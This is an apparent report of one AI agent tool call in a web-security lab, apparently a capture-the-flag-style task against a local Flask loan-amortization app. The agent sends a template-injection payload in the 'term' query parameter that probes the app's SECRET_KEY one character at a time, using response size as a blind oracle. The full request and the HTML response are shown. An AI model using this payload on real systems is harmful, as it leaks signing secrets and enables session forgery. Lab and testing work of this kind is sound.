# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: test_config_index
- **Call ID**: 3KYrGS2oYtuizbuv8bMVOZvDvYJ

## Parameters

Parameter generation took **10.64s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "test_config_index",
  "params": {
    "url": "http://127.0.0.1:32806/amortization",
    "method": "GET",
    "query-params": "term=(config['SECRET_KEY'][0]=='a')+1",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10,
    "https": "auto"
  },
  "call_expectations": "~3s, success if 200 with body 1139 (2 rows, True means SECRET_KEY[0]=='a') or 986 (1 row, False means different char) proving config dict [] indexing works; 500 means config access blocked in sandbox"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI'
https: auto
method: GET
query-params: term=(config['SECRET_KEY'][0]=='a')+1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32806/amortization
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32806/amortization)
[info] request packet (317 bytes):
GET /amortization?term=%28config%5B%27SECRET_KEY%27%5D%5B0%5D%3D%3D%27a%27%29%2B1 HTTP/1.1
Host: 127.0.0.1:32806
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvXWA.Q_BNhi2TICT5iTG1KoWAkFvELXI


[info] remote 127.0.0.1:32806 is open
[info] dns: 108ns, connect: 202.792µs, server: 10.978109ms, total: 22.076358ms
[info] response: HTTP/1.1 200 OK (body size: 986)
[info] request packet [size:317] saved to /home/djx/yakit-projects/temp/http-request-1025343837.txt
[info] response packet [size:1224] saved to /home/djx/yakit-projects/temp/http-response-3485735677.txt
[info] response packet (1224 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Tue, 08 Dec 2026 19:00:59 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amortization Table</title>
    <i>This feature is not yet fully implented.</i>
    <style>
        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
        }
        th, td {
            border: 1px solid black;
            padding: 8px;
            text-align: center;
        }
    </style>
</head>
<body>
    <h2>Amortization Table</h2>
    <table id="paymentTable">
        <thead>
            <tr>
                <th>Payment Number</th>
                <th>Principal</th>
                <th>Interest</th>
            </tr>
        </thead>
        <tbody>
            
                <tr>
                    <td>1</td>
                    <td>N/A</td>
                    <td>N/A</td>
                </tr>
            
        </tbody>
    </table>
</body>
</html>
    
``````````

## STDERR

(empty)
